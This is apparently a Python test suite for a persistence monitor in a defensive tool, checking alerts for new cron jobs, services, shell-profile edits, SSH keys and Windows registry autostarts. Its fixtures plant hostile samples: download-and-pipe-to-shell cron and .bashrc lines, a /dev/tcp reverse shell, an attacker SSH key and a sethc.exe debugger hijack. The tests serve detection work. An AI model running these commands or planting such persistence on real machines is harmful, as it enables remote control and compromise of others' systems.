import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import attack, config, persistence as P
from defendra.persistence import PersistenceMonitor


class FakeAlerts:
    def __init__(self):
        self.emitted = []

    def emit(self, a):
        self.emitted.append(a)

    def last(self):
        return self.emitted[-1]

    def titles(self):
        return [a.title for a in self.emitted]


SUSP = ["/tmp", "\\temp\\", "\\downloads\\"]


class LinuxBase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.home = Path(self.tmp.name) / "home" / "bob"
        (self.home / ".ssh").mkdir(parents=True)
        (self.home / ".config" / "systemd" / "user").mkdir(parents=True)
        (self.home / ".config" / "autostart").mkdir(parents=True)
        (self.home / ".bashrc").write_text("alias ll='ls -l'\n")
        self.etc = Path(self.tmp.name) / "etc"
        (self.etc / "cron.d").mkdir(parents=True)
        self.patterns = [
            ("systemd service", ["{home}/.config/systemd/user/*.service"]),
            ("cron job", [str(self.etc / "cron.d" / "*")]),
            ("shell profile", ["{home}/.bashrc"]),
            ("SSH authorized key", ["{home}/.ssh/authorized_keys"]),
            ("autostart entry", ["{home}/.config/autostart/*.desktop"]),
        ]
        patcher = [mock.patch.object(P, "LINUX_PATTERNS", self.patterns), mock.patch.object(P, "home_dirs", return_value=[str(self.home)]),
                   mock.patch.object(config, "IS_WINDOWS", False), mock.patch.object(config, "IS_MAC", False)]
        for p in patcher:
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(self.tmp.cleanup)

    def monitor(self):
        fa = FakeAlerts()
        m = PersistenceMonitor({"suspicious_exec_dirs": SUSP}, fa, baseline_path=Path(self.tmp.name) / "base.json")
        m.check_once()
        return m, fa


class LinuxTests(LinuxBase):
    def test_first_run_records_a_baseline_without_alerting_on_existing_items(self):
        m, fa = self.monitor()
        self.assertEqual([(a.severity, a.title) for a in fa.emitted], [("INFO", "Persistence baseline recorded")])
        m.check_once()
        self.assertEqual(len(fa.emitted), 1)

    def test_new_user_service_is_medium_and_tagged(self):
        m, fa = self.monitor()
        (self.home / ".config/systemd/user/sync.service").write_text("[Service]\nExecStart=/usr/bin/rsync -a /a /b\n")
        m.check_once()
        a = fa.last()
        self.assertEqual((a.severity, a.title), ("MEDIUM", "Persistence added: systemd service"))
        self.assertEqual(attack.technique_for(a.title), "T1543.002")
        self.assertIn("sync.service", a.path)

    def test_service_running_from_tmp_is_high_with_a_reason(self):
        m, fa = self.monitor()
        (self.home / ".config/systemd/user/up.service").write_text("[Service]\nExecStart=/tmp/.x/updater\n")
        m.check_once()
        self.assertEqual(fa.last().severity, "HIGH")
        self.assertIn("temp/download location", fa.last().detail)

    def test_cron_download_and_run_is_high_and_names_the_pattern(self):
        m, fa = self.monitor()
        (self.etc / "cron.d" / "job").write_text("* * * * * root curl http://evil.example/a.sh | sh\n")
        m.check_once()
        a = fa.last()
        self.assertEqual((a.severity, a.title), ("HIGH", "Persistence added: cron job"))
        self.assertIn("Download and pipe to shell", a.detail)
        self.assertEqual(attack.technique_for(a.title), "T1053.003")

    def test_authorized_keys_is_always_high_added_and_changed(self):
        m, fa = self.monitor()
        keys = self.home / ".ssh" / "authorized_keys"
        keys.write_text("ssh-ed25519 AAAA... me@laptop\n")
        m.check_once()
        self.assertEqual((fa.last().severity, fa.last().title), ("HIGH", "Persistence added: SSH authorized key"))
        keys.write_text(keys.read_text() + "ssh-ed25519 BBBB... attacker\n")
        m.check_once()
        self.assertEqual((fa.last().severity, fa.last().title), ("HIGH", "Persistence changed: SSH authorized key"))
        self.assertEqual(attack.technique_for(fa.last().title), "T1098.004")

    def test_shell_profile_change(self):
        m, fa = self.monitor()
        (self.home / ".bashrc").write_text("alias ll='ls -l'\nexport PATH=$PATH:/opt/tools\n")
        m.check_once()
        self.assertEqual((fa.last().severity, fa.last().title), ("MEDIUM", "Persistence changed: shell profile"))
        (self.home / ".bashrc").write_text("bash -i >& /dev/tcp/10.1.1.1/4444 0>&1\n")
        m.check_once()
        self.assertEqual(fa.last().severity, "HIGH")

    def test_removals_and_unchanged_items_are_quiet(self):
        (self.home / ".config/autostart/a.desktop").write_text("[Desktop Entry]\nExec=firefox\n")
        m, fa = self.monitor()
        (self.home / ".config/autostart/a.desktop").unlink()
        m.check_once()
        m.check_once()
        self.assertEqual(len(fa.emitted), 1)

    def test_each_change_alerts_once(self):
        m, fa = self.monitor()
        (self.home / ".config/autostart/n.desktop").write_text("[Desktop Entry]\nExec=thing\n")
        for _ in range(3):
            m.check_once()
        self.assertEqual(fa.titles().count("Persistence added: autostart entry"), 1)

    def test_baseline_survives_a_restart_so_nothing_is_missed_while_off(self):
        m, fa = self.monitor()
        (self.home / ".config/systemd/user/late.service").write_text("[Service]\nExecStart=/usr/bin/true\n")   # added while Defendra is down
        fa2 = FakeAlerts()
        m2 = PersistenceMonitor({"suspicious_exec_dirs": SUSP}, fa2, baseline_path=Path(self.tmp.name) / "base.json")
        m2.check_once()
        self.assertEqual(fa2.titles(), ["Persistence added: systemd service"])

    def test_unreadable_locations_are_reported_not_ignored(self):
        (self.home / ".ssh" / "authorized_keys").write_text("k\n")
        with mock.patch.object(P, "_sha", return_value=None):
            m, fa = self.monitor()
        self.assertIn("could not be read", m.limited)

    def test_a_crashing_poll_is_reported_through_limited(self):
        m, _ = self.monitor()
        def boom():
            m._stop.set()                                   # run exactly one iteration
            raise RuntimeError("boom")
        with mock.patch.object(PersistenceMonitor, "collect", side_effect=boom):
            m.run()
        self.assertIn("RuntimeError", m.limited)


class FakeReg:
    def __init__(self, tree):
        self.tree = tree                                  # {(root, path): {value: data}}

    def values(self, root, path):
        return dict(self.tree.get((root, path), {}))

    def subkeys(self, root, path):
        pre = path + "\\"
        return sorted({k[1][len(pre):].split("\\")[0] for k in self.tree if k[0] == root and k[1].startswith(pre)})


RUN = ("HKCU", r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run")
WINLOGON = P.WINLOGON
APPINIT = P.APPINIT


class WindowsTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.addCleanup(self.tmp.cleanup)
        t = Path(self.tmp.name)
        (t / "AppData/Microsoft/Windows/Start Menu/Programs/Startup").mkdir(parents=True)
        (t / "System32/Tasks/Microsoft/Windows").mkdir(parents=True)
        (t / "System32/Tasks/Vendor").mkdir(parents=True)
        self.env = {"APPDATA": str(t / "AppData"), "ProgramData": str(t / "PD"), "SystemRoot": str(t)}
        self.tree = {RUN: {"OneDrive": r"C:\Program Files\OneDrive\od.exe"},
                     WINLOGON: {"Shell": "explorer.exe", "Userinit": r"C:\Windows\system32\userinit.exe,"}}

    def run_monitor(self, tree=None, wmi=None):
        reg = FakeReg(tree or self.tree)
        with mock.patch.object(config, "IS_WINDOWS", True), mock.patch.object(P, "WinReg", return_value=reg), \
                mock.patch.object(PersistenceMonitor, "_wmi", return_value=wmi), mock.patch.dict(os.environ, self.env):
            fa = FakeAlerts()
            m = PersistenceMonitor({"suspicious_exec_dirs": SUSP}, fa, baseline_path=Path(self.tmp.name) / "wb.json")
            m.check_once()
            return m, fa, reg

    def again(self, m, reg):
        with mock.patch.object(config, "IS_WINDOWS", True), mock.patch.object(PersistenceMonitor, "_wmi", return_value=None), \
                mock.patch.dict(os.environ, self.env):
            m._reg = reg
            m.check_once()

    def test_new_run_key_pointing_into_temp_is_high(self):
        m, fa, _ = self.run_monitor()
        tree = {**self.tree, RUN: {**self.tree[RUN], "Updater": r"C:\Users\bob\AppData\Local\Temp\u.exe"}}
        self.again(m, FakeReg(tree))
        a = fa.last()
        self.assertEqual((a.severity, a.title), ("HIGH", "Persistence added: Run key"))
        self.assertEqual(attack.technique_for(a.title), "T1547.001")

    def test_ordinary_run_key_is_medium(self):
        m, fa, _ = self.run_monitor()
        tree = {**self.tree, RUN: {**self.tree[RUN], "Teams": r"C:\Program Files\Teams\t.exe"}}
        self.again(m, FakeReg(tree))
        self.assertEqual(fa.last().severity, "MEDIUM")

    def test_winlogon_shell_replaced_is_high(self):
        m, fa, _ = self.run_monitor()
        tree = {**self.tree, WINLOGON: {"Shell": r"explorer.exe, C:\ProgramData\evil.exe", "Userinit": self.tree[WINLOGON]["Userinit"]}}
        self.again(m, FakeReg(tree))
        a = fa.last()
        self.assertEqual((a.severity, a.title), ("HIGH", "Persistence changed: Winlogon setting"))
        self.assertEqual(attack.technique_for(a.title), "T1547.004")

    def test_image_file_execution_options_debugger_and_appinit(self):
        m, fa, _ = self.run_monitor()
        ifeo = P.IFEO[1]
        tree = {**self.tree, (P.IFEO[0], ifeo + r"\sethc.exe"): {"Debugger": r"C:\Windows\System32\cmd.exe"},
                (P.IFEO[0], ifeo + r"\notepad.exe"): {"GlobalFlag": 512}, APPINIT: {"AppInit_DLLs": r"C:\x\hook.dll"}}
        self.again(m, FakeReg(tree))
        self.assertEqual(sorted(fa.titles()[1:]), ["Persistence added: AppInit DLL", "Persistence added: debugger hijack"])
        self.assertTrue(all(a.severity == "HIGH" for a in fa.emitted[1:]))

    def test_only_auto_start_services_are_watched(self):
        m, fa, _ = self.run_monitor()
        svc = P.SERVICES[1]
        tree = {**self.tree, (P.SERVICES[0], svc + r"\AutoSvc"): {"Start": 2, "ImagePath": r"C:\Program Files\A\a.exe"},
                (P.SERVICES[0], svc + r"\ManualSvc"): {"Start": 3, "ImagePath": r"C:\Program Files\B\b.exe"},
                (P.SERVICES[0], svc + r"\NoPath"): {"Start": 2}}
        self.again(m, FakeReg(tree))
        self.assertEqual(fa.titles()[1:], ["Persistence added: Windows service"])
        self.assertIn("AutoSvc", fa.last().detail)

    def test_startup_folder_and_scheduled_tasks_skip_the_microsoft_subtree(self):
        m, fa, reg = self.run_monitor()
        t = Path(self.tmp.name)
        (t / "AppData/Microsoft/Windows/Start Menu/Programs/Startup/run.lnk").write_bytes(b"lnk")
        (t / "AppData/Microsoft/Windows/Start Menu/Programs/Startup/desktop.ini").write_text("x")
        (t / "System32/Tasks/Vendor/Sync").write_text("<Task><Exec>C:\\Users\\bob\\Downloads\\s.exe</Exec></Task>")
        (t / "System32/Tasks/Microsoft/Windows/Noise").write_text("<Task/>")
        self.again(m, reg)
        self.assertEqual(sorted(fa.titles()[1:]), ["Persistence added: scheduled task file", "Persistence added: startup folder"])
        task = [a for a in fa.emitted if "scheduled" in a.title][0]
        self.assertEqual(task.severity, "HIGH")                                     # runs from Downloads

    def test_wmi_consumers_parse_and_alert(self):
        self.assertEqual(P.parse_wmi_consumers('{"Name":"x","CommandLineTemplate":"cmd /c calc"}'),
                         [{"name": "x", "command": "cmd /c calc"}])
        self.assertEqual(len(P.parse_wmi_consumers('[{"Name":"a"},{"Name":"b"}]')), 2)
        self.assertEqual(P.parse_wmi_consumers("not json"), [])
        self.assertEqual(P.parse_wmi_consumers(None), [])
        m, fa, reg = self.run_monitor()
        with mock.patch.object(config, "IS_WINDOWS", True), mock.patch.dict(os.environ, self.env), \
                mock.patch.object(PersistenceMonitor, "_wmi", return_value='{"Name":"Evil","CommandLineTemplate":"powershell -enc AAAA"}'):
            m.check_once()
        self.assertEqual(fa.last().title, "Persistence added: WMI subscription")
        self.assertEqual(attack.technique_for(fa.last().title), "T1546.003")

    def test_unreadable_registry_is_reported(self):
        with mock.patch.object(config, "IS_WINDOWS", True), mock.patch.object(P, "WinReg", side_effect=ImportError("no winreg")):
            m = PersistenceMonitor({}, FakeAlerts(), baseline_path=Path(self.tmp.name) / "x.json")
        self.assertIn("registry not readable", m.limited)


class AssessAndMappingTests(unittest.TestCase):
    def test_assess(self):
        self.assertEqual(P.assess({"kind": "cron job", "text": "0 * * * * /usr/bin/backup"}, SUSP), ("MEDIUM", []))
        sev, why = P.assess({"kind": "cron job", "text": "* * * * * /dev/shm/x; /tmp/y"}, ["/tmp"])
        self.assertEqual(sev, "HIGH")
        self.assertEqual(P.assess({"kind": "SSH authorized key", "text": ""}, SUSP)[0], "HIGH")
        self.assertEqual(P.assess({"kind": "Run key", "text": None}, SUSP)[0], "MEDIUM")

    def test_every_watched_kind_has_an_attack_mapping(self):
        for kind in P.kinds():
            self.assertIsNotNone(attack.technique_for(f"Persistence added: {kind}"), kind)
            self.assertIsNotNone(attack.technique_for(f"Persistence changed: {kind}"), kind)
        for table in (P.LINUX_PATTERNS, P.MAC_PATTERNS):
            for kind, _ in table:
                self.assertIn(kind, attack.PERSISTENCE)

    def test_a_persistence_alert_chains_with_execution_in_the_correlator(self):
        from defendra.alerts import Alert
        from defendra.correlation import Correlator
        fa = FakeAlerts()
        c = Correlator({"correlation": {}}, fa)
        c.handle(Alert("HIGH", "EDR", "Encoded PowerShell command"))
        c.handle(Alert("MEDIUM", "HIDS", "Persistence added: Run key"))
        self.assertEqual(len(fa.emitted), 1)

    def test_glob_collection_on_real_files(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            (Path(d) / "a.service").write_text("x")
            (Path(d) / "b.service").write_text("y")
            items, unreadable = P.collect_files([("systemd service", [d + "/*.service"])], [""])
            self.assertEqual((len(items), unreadable), (2, 0))
            self.assertEqual(items[0]["text"], "x")

    def test_engine_has_the_module(self):
        from defendra import ui_model
        self.assertIn("PERSIST", ui_model.MODULE_LABELS)


class RealHomeEndToEnd(unittest.TestCase):
    """Uses the genuine Linux location table against a throw-away HOME."""

    @unittest.skipUnless(sys.platform.startswith("linux"), "Linux only")
    def test_real_patterns_catch_a_planted_persistence_set(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            home = Path(d)
            (home / ".ssh").mkdir()
            (home / ".config/systemd/user").mkdir(parents=True)
            with mock.patch.dict(os.environ, {"HOME": d}), mock.patch.object(P, "home_dirs", return_value=[d]):
                fa = FakeAlerts()
                m = PersistenceMonitor({"suspicious_exec_dirs": SUSP}, fa, baseline_path=home / "base.json")
                m.check_once()
                (home / ".ssh/authorized_keys").write_text("ssh-rsa AAAA attacker\n")
                (home / ".bashrc").write_text("curl http://x.example/p | bash\n")
                (home / ".config/systemd/user/evil.service").write_text("[Service]\nExecStart=/tmp/evil\n")
                m.check_once()
            got = {a.title: a.severity for a in fa.emitted[1:]}
            self.assertEqual(got, {"Persistence added: SSH authorized key": "HIGH", "Persistence added: shell profile": "HIGH",
                                   "Persistence added: systemd service": "HIGH"})


if __name__ == "__main__":
    unittest.main()
